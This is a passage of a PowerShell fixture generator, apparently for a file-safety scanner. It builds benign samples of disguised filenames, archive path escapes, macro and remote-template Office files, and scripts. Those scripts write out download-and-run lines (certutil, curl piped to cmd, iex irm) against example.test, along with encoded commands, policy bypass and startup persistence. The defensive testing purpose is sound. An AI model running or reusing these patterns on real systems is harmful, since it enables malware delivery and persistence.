        Set-Content -LiteralPath $f -Stream Zone.Identifier -Value ('[ZoneTransfer]' + $cr + 'ZoneId=4' + $cr + 'ReferrerUrl=https://example.test/index.html')
        PcgInAdd $list $f 'F-MOTW-01' 'info' @{ }
    } catch { Write-Warning ('MOTW-01b skipped: ' + $_.Exception.Message) }

    # ---- F-MOTW-02 (watch folder, no Zone.Identifier stream) -----------------
    try {
        $wd = Join-Path $Dir 'watch-a'
        [void](New-Item -ItemType Directory -Force -Path $wd)
        $f = Join-Path $wd 'meeting-photo.png'
        PcgInWriteBytes $f ([byte[]](0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0))
        PcgInAdd $list $f 'F-MOTW-02' 'info' @{ watch_dir = $true }
    } catch { Write-Warning ('MOTW-02a skipped: ' + $_.Exception.Message) }
    try {
        $wd = Join-Path $Dir 'watch-b'
        [void](New-Item -ItemType Directory -Force -Path $wd)
        $f = Join-Path $wd 'reading-list.txt'
        PcgInWriteText $f ('Chapter 1' + $cr + 'Chapter 2' + $cr + 'Chapter 3' + $cr)
        PcgInAdd $list $f 'F-MOTW-02' 'info' @{ watch_dir = $true }
    } catch { Write-Warning ('MOTW-02b skipped: ' + $_.Exception.Message) }

    # ---- F-SIG-01 / F-SIG-03 (copy of a real signed binary; never executed) ---
    $signed = $null
    try { $signed = PcgInFindSigned } catch { Write-Warning ('signed binary search failed: ' + $_.Exception.Message) }
    if ($signed) {
        try {
            $f = Join-Path $Dir 'vendor-updater-tampered.exe'
            $bytes = [System.IO.File]::ReadAllBytes($signed)
            $bytes[0x50] = [byte]($bytes[0x50] -bxor 0x20)
            PcgInWriteBytes $f $bytes
            PcgInAdd $list $f 'F-SIG-01' 'danger' @{ }
        } catch { Write-Warning ('SIG-01 skipped: ' + $_.Exception.Message) }
        try {
            $f = Join-Path $Dir 'vendor-updater-original.exe'
            Copy-Item -LiteralPath $signed -Destination $f -Force
            PcgInAdd $list $f 'F-SIG-03' 'info' @{ }
        } catch { Write-Warning ('SIG-03 skipped: ' + $_.Exception.Message) }
    } else {
        Write-Warning 'no embedded-signature binary found: F-SIG-01 and F-SIG-03 skipped'
    }

    # ---- F-SIG-02 (PE with no signature; other executable extensions) ---------
    try {
        $f = Join-Path $Dir 'screen-saver-demo.scr'
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-SIG-02' 'caution' @{ }
    } catch { Write-Warning ('SIG-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'helper-library.DLL'
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-SIG-02' 'caution' @{ }
    } catch { Write-Warning ('SIG-02b skipped: ' + $_.Exception.Message) }

    # ---- F-EXT-01 (double extension, other pairs) ------------------------------
    try {
        $f = Join-Path $Dir 'lecture-notes.HWPX.bat'
        PcgInWriteText $f ('@echo off' + $cr + 'rem dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-01' 'danger' @{ }
    } catch { Write-Warning ('EXT-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'holiday-song.m4a.scr'
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-EXT-01' 'danger' @{ }
    } catch { Write-Warning ('EXT-01b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'summary.csv.ps1'
        PcgInWriteText $f ('# dummy sample' + $cr + 'Get-Date' + $cr)
        PcgInAdd $list $f 'F-EXT-01' 'danger' @{ }
    } catch { Write-Warning ('EXT-01c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'scan-0001.TIFF.jse'
        PcgInWriteText $f ('// dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-01' 'danger' @{ }
    } catch { Write-Warning ('EXT-01d skipped: ' + $_.Exception.Message) }

    # ---- F-EXT-02 (bidi controls other than the textbook case) ------------------
    try {
        $f = Join-Path $Dir ('quarterly-' + $RLE + 'gpj.vbs')
        PcgInWriteText $f ("' dummy sample" + $cr)
        PcgInAdd $list $f 'F-EXT-02' 'danger' @{ }
    } catch { Write-Warning ('EXT-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir ('meeting-' + $RLI + 'xtx.bat')
        PcgInWriteText $f ('rem dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-02' 'danger' @{ }
    } catch { Write-Warning ('EXT-02b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir ('slides-' + $LRO + 'ptp.cmd')
        PcgInWriteText $f ('rem dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-02' 'danger' @{ }
    } catch { Write-Warning ('EXT-02c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir ('budget-' + $LRI + '2026.csv')
        PcgInWriteText $f ('a,b' + $cr + '1,2' + $cr)
        PcgInAdd $list $f 'F-EXT-02' 'danger' @{ }
    } catch { Write-Warning ('EXT-02d skipped: ' + $_.Exception.Message) }

    # ---- F-EXT-03 (content type differs from the extension) ----------------------
    try {
        $f = Join-Path $Dir 'cover-art.PNG'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget ($env:SystemRoot + '\System32\notepad.exe') -Relative '' -Arguments '' -Name '')
        PcgInAdd $list $f 'F-EXT-03' 'danger' @{ }
    } catch { Write-Warning ('EXT-03a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'podcast-episode-1.m4a'
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-EXT-03' 'danger' @{ }
    } catch { Write-Warning ('EXT-03b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'debug-output.log'
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-EXT-03' 'danger' @{ }
    } catch { Write-Warning ('EXT-03c skipped: ' + $_.Exception.Message) }

    # ---- F-EXT-04 (risky extension, harmless content) ------------------------------
    $ext04 = @(
        @{ n = 'study-guide.scf'; t = ('[Shell]' + $cr + 'Command=2' + $cr + 'IconFile=icon.ico' + $cr) },
        @{ n = 'photos.library-ms'; t = ('<?xml version="1.0" encoding="UTF-8"?>' + $cr + '<libraryDescription></libraryDescription>' + $cr) },
        @{ n = 'bookmark-page.url'; t = ('[InternetShortcut]' + $cr + 'URL=https://example.com/' + $cr) },
        @{ n = 'launcher-stub.appref-ms'; t = ('dummy sample' + $cr) },
        @{ n = 'tweak-sample.reg'; t = ('Windows Registry Editor Version 5.00' + $cr + $cr + '[HKEY_CURRENT_USER\Software\PcgInDummy]' + $cr + '"Value"="1"' + $cr) },
        @{ n = 'display-tuner.settingcontent-ms'; t = ('<?xml version="1.0" encoding="UTF-8"?>' + $cr + '<PCSettings></PCSettings>' + $cr) },
        @{ n = 'excel-addon.XLL'; t = ('dummy sample' + $cr) }
    )
    foreach ($x in $ext04) {
        try {
            $f = Join-Path $Dir $x.n
            PcgInWriteText $f $x.t
            PcgInAdd $list $f 'F-EXT-04' 'caution' @{ }
        } catch { Write-Warning ('EXT-04 ' + $x.n + ' skipped: ' + $_.Exception.Message) }
    }
    try {
        $f = Join-Path $Dir 'tools-bundle.JAR'
        New-PcgInRawZip -Path $f -Entries @((PcgInEntry 'META-INF/MANIFEST.MF' ('Manifest-Version: 1.0' + $cr)))
        PcgInAdd $list $f 'F-EXT-04' 'caution' @{ }
    } catch { Write-Warning ('EXT-04 jar skipped: ' + $_.Exception.Message) }

    # ---- F-EXT-05 (long run of blanks before the real extension) --------------------
    try {
        $f = Join-Path $Dir ('invoice-march' + (' ' * 40) + '.cmd')
        PcgInWriteText $f ('rem dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-05' 'danger' @{ }
    } catch { Write-Warning ('EXT-05a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir ('vacation.png' + (' ' * 45) + '.exe')
        PcgInWriteBytes $f $pe
        PcgInAdd $list $f 'F-EXT-05' 'danger' @{ }
    } catch { Write-Warning ('EXT-05b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir ('timesheet' + ($NBSP * 30) + '.js')
        PcgInWriteText $f ('// dummy sample' + $cr)
        PcgInAdd $list $f 'F-EXT-05' 'danger' @{ }
    } catch { Write-Warning ('EXT-05c (non-breaking blanks) skipped: ' + $_.Exception.Message) }

    # ---- F-ARC-01 (executable-looking member inside a zip) --------------------------
    try {
        $f = Join-Path $Dir 'handout-pack.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry 'handout/README.txt' ('read me' + $cr)),
            (PcgInEntry 'handout/Install.CMD' ('rem dummy sample' + $cr)))
        PcgInAdd $list $f 'F-ARC-01' 'caution' @{ }
    } catch { Write-Warning ('ARC-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'media-pack.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry 'media/cover.png' 'not really a png'),
            @{ name = 'media/open-me.LNK'; data = (New-PcgInLnkBytes -LocalTarget ($env:SystemRoot + '\System32\notepad.exe') -Relative '' -Arguments '' -Name '') })
        PcgInAdd $list $f 'F-ARC-01' 'caution' @{ }
    } catch { Write-Warning ('ARC-01b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'old-tools.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry 'docs/notes.md' 'notes'),
            (PcgInEntry 'bin/helper.hta' ('<html><body>dummy sample</body></html>' + $cr)))
        PcgInAdd $list $f 'F-ARC-01' 'caution' @{ }
    } catch { Write-Warning ('ARC-01c skipped: ' + $_.Exception.Message) }

    # ---- F-ARC-02 (disguised names inside a zip) ----------------------------------------
    try {
        $f = Join-Path $Dir 'trip-pictures.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry 'trip/beach.jpg.scr' 'dummy'),
            (PcgInEntry 'trip/readme.txt' 'hello'))
        PcgInAdd $list $f 'F-ARC-02' 'danger' @{ }
    } catch { Write-Warning ('ARC-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'forms-bundle.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry ('forms/invoice-' + $RLO + 'fdp.bat') ('rem dummy sample' + $cr)))
        PcgInAdd $list $f 'F-ARC-02' 'danger' @{ }
    } catch { Write-Warning ('ARC-02b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'notes-bundle.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry ('notes/readme' + $RLO + 'cod.txt') 'plain text only'))
        PcgInAdd $list $f 'F-ARC-02' 'danger' @{ }
    } catch { Write-Warning ('ARC-02c (bidi only) skipped: ' + $_.Exception.Message) }

    # ---- F-ARC-03 (path escapes) ---------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'update-files.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry ('..\..\Startup\' + 'note.txt') 'dummy'))
        PcgInAdd $list $f 'F-ARC-03' 'danger' @{ }
    } catch { Write-Warning ('ARC-03a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'docs-bundle.zip'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry 'docs/../../../outside/readme.txt' 'dummy'))
        PcgInAdd $list $f 'F-ARC-03' 'danger' @{ }
    } catch { Write-Warning ('ARC-03b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'drive-letter.zip'
        $drv = 'D' + ':'
        New-PcgInRawZip -Path $f -Entries @(
            (PcgInEntry ($drv + '/drop/readme.txt') 'dummy'))
        PcgInAdd $list $f 'F-ARC-03' 'danger' @{ }
    } catch { Write-Warning ('ARC-03c skipped: ' + $_.Exception.Message) }

    # ---- F-ARC-04 (encrypted flag; real high-ratio deflate stream) ---------------------------------
    try {
        $f = Join-Path $Dir 'locked-archive.zip'
        $junk = New-Object byte[] 64
        for ($i = 0; $i -lt 64; $i++) { $junk[$i] = [byte](($i * 37 + 11) -band 255) }
        New-PcgInRawZip -Path $f -Entries @(
            @{ name = 'secret/plan.docx'; data = $junk; method = 8; flags = 1; usize = 200 })
        PcgInAdd $list $f 'F-ARC-04' 'caution' @{ }
    } catch { Write-Warning ('ARC-04a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'padded-data.zip'
        $zeros = New-Object byte[] 200000
        $os = New-Object System.IO.MemoryStream
        $df = New-Object System.IO.Compression.DeflateStream($os, [System.IO.Compression.CompressionMode]::Compress, $true)
        $df.Write($zeros, 0, $zeros.Length)
        $df.Dispose()
        $packed = $os.ToArray()
        New-PcgInRawZip -Path $f -Entries @(
            @{ name = 'data/blank.bin'; data = $packed; method = 8; usize = $zeros.Length; crc = (Get-PcgInCrc32 -Bytes $zeros) })
        PcgInAdd $list $f 'F-ARC-04' 'caution' @{ }
    } catch { Write-Warning ('ARC-04b skipped: ' + $_.Exception.Message) }

    # ---- F-ARC-05 / F-ARC-06 (disk images through IMAPI2FS) ----------------------------------------------
    try {
        $st = Join-Path $Dir 'stage-iso-1'
        [void](New-Item -ItemType Directory -Force -Path $st)
        PcgInWriteBytes (Join-Path $st 'SETUP.EXE') $pe
        PcgInWriteText (Join-Path $st 'README.TXT') ('dummy readme' + $cr)
        $f = Join-Path $Dir 'installer-disc.iso'
        New-PcgInIso -Path $f -Stage $st -FileSystems 1
        PcgInAdd $list $f 'F-ARC-05' 'danger' @{ }
    } catch { Write-Warning ('ARC-05a skipped: ' + $_.Exception.Message) }
    try {
        $st = Join-Path $Dir 'stage-iso-2'
        [void](New-Item -ItemType Directory -Force -Path $st)
        PcgInWriteBytes (Join-Path $st 'PHOTOS.LNK') (New-PcgInLnkBytes -LocalTarget ($env:SystemRoot + '\System32\notepad.exe') -Relative '' -Arguments '' -Name '')
        PcgInWriteText (Join-Path $st 'COVER.JPG') 'not really a jpeg'
        $f = Join-Path $Dir 'family-photos-disc.ISO'
        New-PcgInIso -Path $f -Stage $st -FileSystems 3
        PcgInAdd $list $f 'F-ARC-05' 'danger' @{ }
    } catch { Write-Warning ('ARC-05b skipped: ' + $_.Exception.Message) }
    try {
        $st = Join-Path $Dir 'stage-iso-3'
        [void](New-Item -ItemType Directory -Force -Path $st)
        PcgInWriteText (Join-Path $st 'README.TXT') ('dummy readme' + $cr)
        PcgInWriteText (Join-Path $st 'NOTES.TXT') ('dummy notes' + $cr)
        $f = Join-Path $Dir 'udf-only-disc.iso'
        New-PcgInIso -Path $f -Stage $st -FileSystems 4
        PcgInAdd $list $f 'F-ARC-06' 'info' @{ }
    } catch { Write-Warning ('ARC-06 udf skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'project-backup.7z'
        $b = New-Object byte[] 96
        $m = [byte[]](0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0x00, 0x04)
        [Buffer]::BlockCopy($m, 0, $b, 0, 8)
        PcgInWriteBytes $f $b
        PcgInAdd $list $f 'F-ARC-06' 'info' @{ }
    } catch { Write-Warning ('ARC-06 7z skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'old-release.RAR'
        $b = New-Object byte[] 96
        $m = [byte[]](0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x00, 0xCF, 0x90, 0x73, 0x00, 0x00, 0x0D, 0x00)
        [Buffer]::BlockCopy($m, 0, $b, 0, $m.Length)
        PcgInWriteBytes $f $b
        PcgInAdd $list $f 'F-ARC-06' 'info' @{ }
    } catch { Write-Warning ('ARC-06 rar4 skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'new-release.rar'
        $b = New-Object byte[] 96
        $m = [byte[]](0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00)
        [Buffer]::BlockCopy($m, 0, $b, 0, $m.Length)
        PcgInWriteBytes $f $b
        PcgInAdd $list $f 'F-ARC-06' 'info' @{ }
    } catch { Write-Warning ('ARC-06 rar5 skipped: ' + $_.Exception.Message) }

    # ---- F-OFF-01 / F-OFF-02 / F-OFF-03 / F-OFF-04 -----------------------------------------------------------
    try {
        $f = Join-Path $Dir 'forecast-model.xlsx'
        New-PcgInOoxml -Path $f -Kind 'xl' -Extra @(@{ name = 'xl/vbaProject.bin'; data = $ascii.GetBytes('dummy vba project bytes') })
        PcgInAdd $list $f 'F-OFF-01' 'caution' @{ }
    } catch { Write-Warning ('OFF-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'quarterly-slides.pptx'
        New-PcgInOoxml -Path $f -Kind 'ppt' -Extra @(@{ name = 'ppt/vbaProject.bin'; data = $ascii.GetBytes('dummy vba project bytes') })
        PcgInAdd $list $f 'F-OFF-01' 'caution' @{ }
    } catch { Write-Warning ('OFF-01b skipped: ' + $_.Exception.Message) }
    $offExt = @(
        @{ n = 'Budget-2026.XLSM'; k = 'xl' },
        @{ n = 'theme-pack.potm'; k = 'ppt' },
        @{ n = 'report-addin.xlam'; k = 'xl' },
        @{ n = 'letter-template.dotm'; k = 'word' }
    )
    foreach ($x in $offExt) {
        try {
            $f = Join-Path $Dir $x.n
            New-PcgInOoxml -Path $f -Kind $x.k -Extra @()
            PcgInAdd $list $f 'F-OFF-02' 'caution' @{ }
        } catch { Write-Warning ('OFF-02 ' + $x.n + ' skipped: ' + $_.Exception.Message) }
    }
    try {
        $f = Join-Path $Dir 'welcome-letter.docm'
        $vba = New-PcgInVbaProjectBytes
        $docRel = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
            '<Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>'
        New-PcgInOoxml -Path $f -Kind 'word' -Extra @(
            (PcgInEntry 'word/_rels/document.xml.rels' $docRel),
            @{ name = 'word/vbaProject.bin'; data = $vba })
        PcgInAdd $list $f 'F-OFF-03' 'danger' @{ requires_python = $true }
    } catch { Write-Warning ('OFF-03 skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'project-brief.docx'
        $xmlh = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        $setRel = $xmlh + '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://example.test/tpl/layout.dotm" TargetMode="External"/></Relationships>'
        $setXml = $xmlh + '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>'
        New-PcgInOoxml -Path $f -Kind 'word' -Extra @(
            (PcgInEntry 'word/settings.xml' $setXml),
            (PcgInEntry 'word/_rels/settings.xml.rels' $setRel))
        PcgInAdd $list $f 'F-OFF-04' 'danger' @{ }
    } catch { Write-Warning ('OFF-04a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'meeting-minutes.docx'
        $xmlh = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        $setRel = $xmlh + '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
            '<Relationship TargetMode="External" Target="HTTP://EXAMPLE.TEST/shared/minutes.dotx" Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/></Relationships>'
        $setXml = $xmlh + '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId9"/></w:settings>'
        New-PcgInOoxml -Path $f -Kind 'word' -Extra @(
            (PcgInEntry 'word/settings.xml' $setXml),
            (PcgInEntry 'word/_rels/settings.xml.rels' $setRel))
        PcgInAdd $list $f 'F-OFF-04' 'danger' @{ }
    } catch { Write-Warning ('OFF-04b skipped: ' + $_.Exception.Message) }

    # ---- F-SCR-01 (download then run) ---------------------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'refresh-tool.bat'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('cert' + 'util -url' + 'cache -split -f https://example.test/drop/pack.bin %TEMP%\pack.bin') + $cr +
            ('start ' + '"" "%TEMP%\pack.bin"') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-01' 'danger' @{ }
    } catch { Write-Warning ('SCR-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'fetch-and-go.vbs'
        $t = ("' dummy sample - never run") + $cr +
            ('Set http = CreateObject("Msxml2.' + 'ServerXML' + 'HTTP.6.0")') + $cr +
            ('http.Open "GET", "https://example.test/stage.txt", False') + $cr +
            ('http.Send') + $cr +
            ('Set sh = CreateObject("WScript' + '.Shell")') + $cr +
            ('r = sh.Ru' + 'n("cmd /c echo done", 1, True)') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-01' 'danger' @{ }
    } catch { Write-Warning ('SCR-01b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'quick-boot.ps1'
        $t = '# dummy sample - never run' + $cr +
            "`$u = 'https://example.test/s.txt'" + $cr +
            ('i' + 'ex (i' + 'rm $u)') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-01' 'danger' @{ }
    } catch { Write-Warning ('SCR-01c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'one-liner-setup.cmd'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('cu' + 'rl.exe -fsSL https://example.test/i.cmd | cm' + 'd') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-01' 'danger' @{ }
    } catch { Write-Warning ('SCR-01d skipped: ' + $_.Exception.Message) }

    # ---- F-SCR-02 (hidden commands) ----------------------------------------------------------------------------------------
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("Write-Host 'pcguard dummy sample'"))
    try {
        $f = Join-Path $Dir 'maintenance-task.cmd'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('pw' + 'sh.exe -NoLogo -ec ' + $b64) + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-02' 'danger' @{ }
    } catch { Write-Warning ('SCR-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'reverse-text.vbs'
        $t = ("' dummy sample - never run") + $cr +
            ('Exec' + 'ute StrRe' + 'verse("0 = x")') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-02' 'danger' @{ }
    } catch { Write-Warning ('SCR-02b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'escaped-text.js'
        $t = ('// dummy sample - never run') + $cr +
            ('ev' + 'al(unes' + 'cape("%76%61%72%20%78%3D%31"));') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-02' 'danger' @{ }
    } catch { Write-Warning ('SCR-02c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'decode-run.psm1'
        $t = '# dummy sample - never run' + $cr +
            ("`$b = [Convert]::From" + "Base64String('" + $b64 + "')") + $cr +
            ('i' + 'ex ([Text.Encoding]::Unicode.GetString($b))') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-02' 'danger' @{ }
    } catch { Write-Warning ('SCR-02d skipped: ' + $_.Exception.Message) }

    # ---- F-SCR-03 (policy bypass / hidden window) ----------------------------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'nightly-job.bat'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('power' + 'shell.exe -NoProfile /ExecutionP' + 'olicy Bypass -File .\job.ps1') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-03' 'caution' @{ }
    } catch { Write-Warning ('SCR-03a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'policy-helper.psm1'
        $t = '# dummy sample - never run' + $cr +
            ('Set-Execution' + 'Policy -Scope Process -Force Unrestricted') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-03' 'caution' @{ }
    } catch { Write-Warning ('SCR-03b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'quiet-runner.vbs'
        $t = ("' dummy sample - never run") + $cr +
            ('Set sh = CreateObject("WScript' + '.Shell")') + $cr +
            ('r = sh.Ru' + 'n("notepad.exe", 0, False)') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-03' 'caution' @{ }
    } catch { Write-Warning ('SCR-03c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'window-tweak.ps1'
        $t = '# dummy sample - never run' + $cr +
            ('$psi = New-Object System.Diagnostics.ProcessStartInfo') + $cr +
            ("`$psi.WindowStyle = 'Hid" + "den'") + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-03' 'caution' @{ }
    } catch { Write-Warning ('SCR-03d skipped: ' + $_.Exception.Message) }

    # ---- F-SCR-04 (start-up registration) ---------------------------------------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'login-helper.bat'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('re' + 'g add "HKCU\Software\Microsoft\Windows\Current' + 'Version\RunOnce" /v PcgInDummy /d "notepad.exe" /f') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-04' 'caution' @{ }
    } catch { Write-Warning ('SCR-04a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'timer-setup.ps1'
        $t = '# dummy sample - never run' + $cr +
            ('$a = New-' + 'ScheduledTaskAction -Execute notepad.exe') + $cr +
            ('Regis' + 'ter-ScheduledTask -TaskName PcgInDummy -Action $a') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-04' 'caution' @{ }
    } catch { Write-Warning ('SCR-04b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'service-install.cmd'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('sc.exe cre' + 'ate PcgInDummySvc binPath= "notepad.exe"') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-04' 'caution' @{ }
    } catch { Write-Warning ('SCR-04c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'startup-copy.vbs'
        $t = ("' dummy sample - never run") + $cr +
            ('Set sh = CreateObject("WScript' + '.Shell")') + $cr +
            ('p = sh.Special' + 'Folders("Startup")') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-04' 'caution' @{ }
    } catch { Write-Warning ('SCR-04d skipped: ' + $_.Exception.Message) }

    # ---- F-SCR-05 (shell host calls) -----------------------------------------------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'open-helper.js'
        $t = ('// dummy sample - never run') + $cr +
            ('var sa = new ActiveX' + 'Object("Shell.Appli' + 'cation");') + $cr +
            ('sa.Shell' + 'Execute("notepad.exe");') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-05' 'caution' @{ }
    } catch { Write-Warning ('SCR-05a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'com-demo.ps1'
        $t = '# dummy sample - never run' + $cr +
            ('$s = New-Object -Com' + 'Object Shell.Appli' + 'cation') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-05' 'caution' @{ }
    } catch { Write-Warning ('SCR-05b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'about-launcher.cmd'
        $t = '@echo off' + $cr + 'rem dummy sample - never run' + $cr +
            ('ms' + 'hta.exe "%~dp0about.hta"') + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-05' 'caution' @{ }
    } catch { Write-Warning ('SCR-05c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'about-page.hta'
        $t = '<html><head><title>dummy sample</title>' + $cr +
            '<HTA:APPLICATION ID="x" APPLICATIONNAME="x"/>' + $cr +
            '<script language="JScript">' + $cr +
            ('var w = new ActiveX' + 'Object("WScript' + '.Shell");') + $cr +
            '</script></head><body>never run</body></html>' + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-05' 'caution' @{ }
    } catch { Write-Warning ('SCR-05d skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'job-file.wsf'
        $t = '<job id="x"><script language="VBScript">' + $cr +
            ('Set o = CreateObject("Shell.Appli' + 'cation")') + $cr +
            '</script></job>' + $cr
        PcgInWriteText $f $t
        PcgInAdd $list $f 'F-SCR-05' 'caution' @{ }
    } catch { Write-Warning ('SCR-05e skipped: ' + $_.Exception.Message) }

    # ---- F-LNK-01 / F-LNK-02 -----------------------------------------------------------------------------------------------------------------------
    $sys32 = $env:SystemRoot + '\System32\'
    try {
        $f = Join-Path $Dir 'open-notes.lnk'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget ($sys32 + 'notepad.exe') -Relative '' -Arguments 'notes.txt' -Name 'Notes')
        PcgInAdd $list $f 'F-LNK-01' 'caution' @{ }
    } catch { Write-Warning ('LNK-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'syllabus-link.LNK'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget '' -Relative '..\Docs\syllabus.pdf' -Arguments '' -Name '')
